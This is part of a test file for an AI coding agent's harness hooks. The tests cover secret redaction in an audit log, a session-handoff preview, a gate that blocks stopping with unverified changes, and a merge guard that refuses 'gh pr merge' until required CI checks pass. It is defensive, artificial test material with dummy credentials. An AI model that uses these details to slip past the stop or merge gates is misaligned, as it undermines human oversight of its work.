  assert.equal(codex.status, 0);
  assert.equal(codex.stdout, "");
});

test("format-changed-file: formats files in this checkout, never scratchpad or /tmp files", () => {
  const root = "/repo";
  assert.equal(isInsideRepo("/repo/apps/web/page.tsx", root), true);
  assert.equal(isInsideRepo("apps/web/page.tsx", root), true);
  assert.equal(
    isInsideRepo("/tmp/claude-1000/scratchpad/site.html", root),
    false
  );
  assert.equal(isInsideRepo("/repo-other/file.ts", root), false);
  assert.equal(isInsideRepo("../outside.ts", root), false);
});

test("audit-log: redacts credentials but keeps ordinary commands readable", () => {
  for (const [input, secret] of [
    [
      'curl -H "Authorization: Bearer abcdefghijklmnop1234" https://x',
      "abcdefghijklmnop1234",
    ],
    [
      "export GITHUB_TOKEN=ghp_abcdefghijklmnopqrstuvwxyz0123",
      "ghp_abcdefghijklmnopqrstuvwxyz0123",
    ],
    ["psql postgres://app:S3cret@db:5432/app", "S3cret"],
    ["mysql -u root -pHunter22 app", "Hunter22"],
    ["POSTGRES_PASSWORD=changethis uv run pytest", "changethis"],
  ]) {
    const redacted = redactSecrets(input);
    assert.ok(!redacted.includes(secret), redacted);
    assert.match(redacted, REDACTED_MARK);
  }
  for (const ordinary of [
    'git commit -m "fix token refresh"',
    "pnpm test --filter api-key-utils",
  ]) {
    assert.equal(redactSecrets(ordinary), ordinary);
  }
});

test("audit-log: rotates the log once it passes the size cap", () => {
  const dir = mkdtempSync(join(tmpdir(), "audit-log-"));
  try {
    const logPath = join(dir, "audit.log");
    writeFileSync(logPath, "x".repeat(5 * 1024 * 1024 + 1));
    appendAuditLine(logPath, "git status", new Date("2026-10-19T00:00:00Z"));
    assert.ok(existsSync(`${logPath}.1`));
    assert.equal(
      readFileSync(logPath, "utf8"),
      "2026-10-19T00:00:00.000Z\tgit status\n"
    );
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("session-handoff: shows whole entries newest first within the preview budget", () => {
  const entries = Array.from(
    { length: 60 },
    (_, index) =>
      `2026-10-${String(index + 1).padStart(2, "0")} | entry ${index} ${"·".repeat(300)}`
  );
  const output = renderHandoff(entries.join("\n\n"), "/repo/SESSION_LOG.md");
  assert.ok(output.length <= MAX_OUTPUT_CHARS, `${output.length} chars`);
  const body = output.split("\n\n").slice(1);
  assert.match(body[0], NEWEST_ENTRY);
  assert.match(body[1], SECOND_NEWEST_ENTRY);
  assert.ok(body.every((entry) => entry.trim().endsWith("·")));
});

test("session-handoff: splits bullet entries that have no blank line between them", () => {
  const output = renderHandoff(
    "- 2026-10-03T21:52:15Z first\n- 2026-10-03T21:53:52Z second\n  continued\n",
    "/repo/SESSION_LOG.md"
  );
  const body = output.split("\n\n").slice(1);
  assert.match(body[0], SECOND_BULLET);
  assert.match(body[1], FIRST_BULLET);
});

test("session-handoff: orders by each entry's own date and time, not file position", () => {
  // Newest-first head with an appended oldest-first tail, as the real log has.
  const log = [
    "- 2026-12-12 ~09:05 UTC today early",
    "- 2026-12-12 ~20:45 UTC today late",
    "- 2026-12-07 afternoon UTC undated time",
    "- 2026-12-08 ~11:55 UTC tail",
    "- 2026-12-11 ~15:30 UTC yesterday",
  ].join("\n");
  const body = renderHandoff(log, "/repo/SESSION_LOG.md").split("\n").slice(2);
  assert.match(body[0], TODAY_LATE);
  assert.match(body[2], TODAY_EARLY);
  assert.match(body[4], YESTERDAY);
  assert.equal(entrySortKey("2026-12-07 afternoon"), "2026-12-07T00:00:00");
  assert.equal(entrySortKey("- 2026-10-03T21:52:15Z x"), "2026-10-03T21:52:15");
  assert.equal(entrySortKey("2026-12-12 ~9:05 UTC"), "2026-12-12T09:05:00");
  assert.equal(entrySortKey("no date"), "");
});

test("session-handoff: runs from encoded paths and reads only the main checkout log", () => {
  const dir = mkdtempSync(join(tmpdir(), "handoff-path-"));
  try {
    const main = join(dir, "main checkout # % é");
    const linked = join(dir, "linked checkout # % é");
    mkdirSync(join(main, ".git", "worktrees", "task"), { recursive: true });
    const files = [
      ".claude/hooks/session-handoff.mjs",
      ".claude/hooks/main-checkout.mjs",
      "scripts/agents/archive-session-log.mjs",
    ];
    for (const checkout of [main, linked]) {
      for (const relative of files) {
        const target = join(checkout, relative);
        mkdirSync(dirname(target), { recursive: true });
        copyFileSync(join(hooksDir, "../..", relative), target);
      }
    }
    writeFileSync(
      join(linked, ".git"),
      `gitdir: ${join(main, ".git", "worktrees", "task")}\n`
    );
    const mainLog = "2026-10-24 | Test | encoded path handoff\n";
    const linkedLog = "WRONG_WORKTREE_LOG\n";
    writeFileSync(join(main, "SESSION_LOG.md"), mainLog);
    writeFileSync(join(linked, "SESSION_LOG.md"), linkedLog);
    for (const checkout of [main, linked]) {
      const result = spawnSync(
        process.execPath,
        [join(checkout, ".claude/hooks/session-handoff.mjs")],
        { cwd: checkout, encoding: "utf8" }
      );
      assert.equal(result.status, 0, result.stderr);
      assert.ok(result.stdout.includes(mainLog.trim()));
      assert.ok(!result.stdout.includes(linkedLog.trim()));
      assert.equal(readFileSync(join(main, "SESSION_LOG.md"), "utf8"), mainLog);
      assert.equal(
        readFileSync(join(linked, "SESSION_LOG.md"), "utf8"),
        linkedLog
      );
    }
    rmSync(join(main, "SESSION_LOG.md"));
    const missing = spawnSync(
      process.execPath,
      [join(linked, ".claude/hooks/session-handoff.mjs")],
      { cwd: linked, encoding: "utf8" }
    );
    assert.equal(missing.status, 0, missing.stderr);
    assert.equal(missing.stdout, "");
    assert.ok(!existsSync(join(main, "SESSION_LOG.md")));
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("main-checkout: resolves a worktree's .git file to the owning checkout", () => {
  const dir = mkdtempSync(join(tmpdir(), "main-checkout-"));
  try {
    const main = join(dir, "repo");
    const worktree = join(main, ".claude", "worktrees", "task");
    mkdirSync(join(main, ".git", "worktrees", "task"), { recursive: true });
    mkdirSync(worktree, { recursive: true });
    writeFileSync(
      join(worktree, ".git"),
      `gitdir: ${join(main, ".git", "worktrees", "task")}\n`
    );
    assert.equal(mainCheckoutRoot(worktree), main);
    assert.equal(mainCheckoutRoot(main), main);
    assert.equal(mainCheckoutRoot(join(dir, "missing")), join(dir, "missing"));
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("session-handoff: truncates a single oversized entry instead of printing nothing", () => {
  const output = renderHandoff(
    `2026-10-19T00:00:00Z ${"x".repeat(20_000)}`,
    "/repo/SESSION_LOG.md"
  );
  assert.ok(output.length <= MAX_OUTPUT_CHARS + 2);
  assert.match(output, ELLIPSIS);
});

function scratchRepo() {
  const dir = mkdtempSync(join(tmpdir(), "stop-gate-"));
  const git = (...args) =>
    spawnSync("git", args, { cwd: dir, encoding: "utf8" });
  git("init", "--quiet");
  git("config", "user.email", "test@example.com");
  git("config", "user.name", "Test");
  writeFileSync(join(dir, "app.js"), "export const a = 1;\n");
  git("add", ".");
  git("commit", "--quiet", "-m", "base");
  git("update-ref", "refs/remotes/origin/dev", "HEAD");
  return { dir, git };
}

test("verify-before-stop: allows a turn with nothing changed since origin/dev", () => {
  const { dir } = scratchRepo();
  try {
    assert.equal(decideStop(dir), "allow");
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("verify-before-stop: blocks unverified changes once, then lets the agent stop", () => {
  const { dir } = scratchRepo();
  try {
    writeFileSync(join(dir, "app.js"), "export const a = 2;\n");
    assert.equal(decideStop(dir), "block");
    assert.equal(decideStop(dir), "allow");
    writeFileSync(join(dir, "new.js"), "export const b = 1;\n");
    assert.equal(decideStop(dir), "block");
    assert.equal(decideStop(dir, { stopHookActive: true }), "allow");
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("verify-before-stop: verified work stays verified after commit, not after an edit", () => {
  const { dir, git } = scratchRepo();
  try {
    writeFileSync(join(dir, "app.js"), "export const a = 3;\n");
    writeReceipt(dir, { verified: fingerprint(dir, changedFiles(dir)) });
    assert.equal(decideStop(dir), "allow");
    git("commit", "--quiet", "-am", "change");
    assert.equal(decideStop(dir), "allow");
    writeFileSync(join(dir, "app.js"), "export const a = 4;\n");
    assert.equal(decideStop(dir), "block");
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("verify-before-stop: pushed, clean work passes because CI checks it", () => {
  const { dir, git } = scratchRepo();
  const remote = mkdtempSync(join(tmpdir(), "stop-gate-remote-"));
  try {
    spawnSync("git", ["init", "--bare", "--quiet", remote]);
    git("remote", "add", "origin", remote);
    git("checkout", "--quiet", "-b", "task");
    writeFileSync(join(dir, "app.js"), "export const a = 5;\n");
    git("commit", "--quiet", "-am", "change");
    // Committed but not pushed: still needs a check.
    assert.equal(decideStop(dir), "block");
    git("push", "--quiet", "-u", "origin", "task");
    assert.equal(decideStop(dir), "allow");
    // A new edit after the push is unchecked again.
    writeFileSync(join(dir, "app.js"), "export const a = 6;\n");
    assert.equal(decideStop(dir), "block");
  } finally {
    rmSync(dir, { recursive: true, force: true });
    rmSync(remote, { recursive: true, force: true });
  }
});

test("verify-before-stop: gates the checkout the session works in, not the hooks' own", () => {
  const { dir } = scratchRepo();
  try {
    mkdirSync(join(dir, "src"));
    assert.equal(sessionCheckout({ cwd: join(dir, "src") }), realpathSync(dir));
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("verify-before-stop: a rename back onto a verified path still needs verification", () => {
  const { dir, git } = scratchRepo();
  try {
    git("mv", "app.js", "renamed.js");
    git("commit", "--quiet", "-m", "rename");
    writeReceipt(dir, { verified: fingerprint(dir, changedFiles(dir)) });
    writeFileSync(join(dir, "app.js"), "export const back = true;\n");
    assert.equal(decideStop(dir), "block");
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

// A merge into dev with a merge queue arms auto-merge when checks are pending,
// so the pinned merge is allowed only once every required check passed.
const MERGE_ARGS = `--repo Marcus100/grenmet --merge --match-head-commit ${HEAD_SHA}`;
const MERGE_COMMAND = `gh pr merge 3279 ${MERGE_ARGS}`;
const NOT_PASSED = /required checks have not passed/u;
const checkedWith = (checks, extra = {}) =>
  findBlockedPatternWithLookups(MERGE_COMMAND, {
    ...baseIs("dev"),
    lookupChecks: () => checks,
    lookupRequired: () => REQUIRED_CHECKS,
    required: REQUIRED_CHECKS,
    ...extra,
  });

test("the required checks come from the Protect dev ruleset", () => {
  assert.equal(REQUIRED_CHECKS.length, 7);
  assert.ok(REQUIRED_CHECKS.includes("CI Success"));
  assert.equal(requiredCheckNames("/nonexistent/rulesets.json"), null);
});

test("merge: allowed when every required check passed on the head", () => {
  assert.equal(checkedWith(allGreen()), undefined);
  // The REST merge meets the same rule.
  assert.equal(
    findBlockedPatternWithLookups(
      `gh api -X PUT repos/Marcus100/grenmet/pulls/3279/merge -f sha=${HEAD_SHA} -f merge_method=merge`,
      {
        ...baseIs("dev"),
        lookupChecks: allGreen,
        lookupRequired: () => REQUIRED_CHECKS,
        required: REQUIRED_CHECKS,
      }
    ),
    undefined
  );
});

test("merge: refused while one required check is pending", () => {
  const checks = allGreen();
  checks[2] = { ...checks[2], conclusion: null, status: "in_progress" };
  const hit = checkedWith(checks);
  assert.match(hit, NOT_PASSED);
  assert.match(hit, new RegExp(`${REQUIRED_CHECKS[2]} \\(pending\\)`, "u"));
});

test("merge: refused when one required check failed", () => {
  const checks = allGreen();
  checks[4] = { ...checks[4], conclusion: "failure" };
  const hit = checkedWith(checks);
  assert.match(hit, NOT_PASSED);
  assert.match(hit, new RegExp(`${REQUIRED_CHECKS[4]} \\(failed\\)`, "u"));
});

test("merge: refused when a required check has not started", () => {
  const hit = checkedWith(allGreen().slice(1));
  assert.match(hit, NOT_PASSED);
  assert.match(hit, /\(not started\)/u);
});

test("merge: only the newest run of a check counts", () => {
  const rerun = { ...passing(REQUIRED_CHECKS[0], 99) };
  const stale = { ...rerun, conclusion: "failure", id: 1 };
  assert.equal(checkedWith([stale, ...allGreen().slice(1), rerun]), undefined);
  const failedRerun = { ...rerun, conclusion: "failure", id: 100 };
  assert.match(checkedWith([...allGreen(), failedRerun]), NOT_PASSED);
});

test("merge: refused when checks or the ruleset cannot be read", () => {
  assert.match(checkedWith(null), NOT_PASSED);
  assert.match(checkedWith(allGreen(), { required: null }), NOT_PASSED);
  assert.equal(
    findUnfinishedRequiredCheck(["a"], [passing("a", 1)]),
    undefined
  );
});

test("merge: --disable-auto is allowed alone, --auto stays refused", () => {
  const lookups = { ...baseIs("dev"), lookupChecks: () => [] };
  assert.equal(
    findBlockedPatternWithLookups(
      "gh pr merge 3279 --repo Marcus100/grenmet --disable-auto",
      lookups
    ),
    undefined
  );
  assert.match(
    findBlockedPatternWithLookups(
      "gh pr merge 3279 --repo Other/repo --disable-auto",
      lookups
    ),
    OTHER_REPO
  );
  assert.ok(
    findBlockedPatternWithLookups(
      `gh pr merge 3279 ${MERGE_ARGS} --auto`,
      lookups
    )
  );
});

test("lookupHeadChecks reads the check runs of the head commit", () => {
  const calls = [];
  const spawn = (command, args) => {
    calls.push([command, ...args]);
    return {
      status: 0,
      stdout: `${JSON.stringify(passing("CI Success", 7))}\n`,
    };
  };
  const checks = lookupHeadChecks(
    ["3279", "--repo", "Marcus100/grenmet"],
    HEAD_SHA,
    spawn
  );
  assert.equal(checks[0].name, "CI Success");
  assert.match(calls[0][2], new RegExp(`commits/${HEAD_SHA}/check-runs`, "u"));
  assert.equal(
    lookupHeadChecks(["3279"], HEAD_SHA, () => ({ status: 1, stdout: "" })),
    null
  );
});

test("merge: a check GitHub requires but this checkout's snapshot lacks still blocks", () => {
  // An old or edited worktree snapshot cannot shorten the list.
  const hit = checkedWith(allGreen(), {
    lookupRequired: () => [...REQUIRED_CHECKS, "Brand New Gate"],
    required: REQUIRED_CHECKS.slice(0, 2),
  });
  assert.match(hit, NOT_PASSED);
  assert.match(hit, /Brand New Gate \(not started\)/u);
});

test("merge: refused when GitHub's live required checks cannot be read", () => {
  assert.match(
    checkedWith(allGreen(), { lookupRequired: () => null }),
    /could not be read from GitHub/u
  );
});

test("lookupLiveRequiredChecks reads the active branch rules for dev", () => {
  const calls = [];
  const spawn = (command, args) => {
    calls.push([command, ...args]);
    return { status: 0, stdout: "CI Success\nApply risk tier\n" };
  };
  assert.deepEqual(
    lookupLiveRequiredChecks(["3279", "--repo", "Marcus100/grenmet"], spawn),
    ["CI Success", "Apply risk tier"]
  );
  assert.match(calls[0][2], /repos\/Marcus100\/grenmet\/rules\/branches\/dev/u);
  assert.equal(
    lookupLiveRequiredChecks(["3279"], () => ({ status: 1, stdout: "" })),
    null
  );
  assert.equal(
    lookupLiveRequiredChecks(["3279"], () => ({ status: 0, stdout: "" })),
    null
  );
});

test("merge: --disable-auto only on a PR into dev, and alone", () => {
  const disable = "gh pr merge 3279 --repo Marcus100/grenmet --disable-auto";
  assert.equal(
    findBlockedPatternWithLookups(disable, baseIs("dev")),
    undefined
  );
  for (const base of ["staging", "main", null]) {
    assert.match(
      findBlockedPatternWithLookups(disable, baseIs(base)),
      /agents may disarm only PRs into dev/u
    );
  }
  assert.match(
    findBlockedPatternWithLookups(`${disable} --merge`, baseIs("dev")),
    /disarm on its own/u
  );
  assert.match(
    findBlockedPatternWithLookups(`${disable} --delete-branch`, baseIs("dev")),
    /disarm on its own/u
  );
});
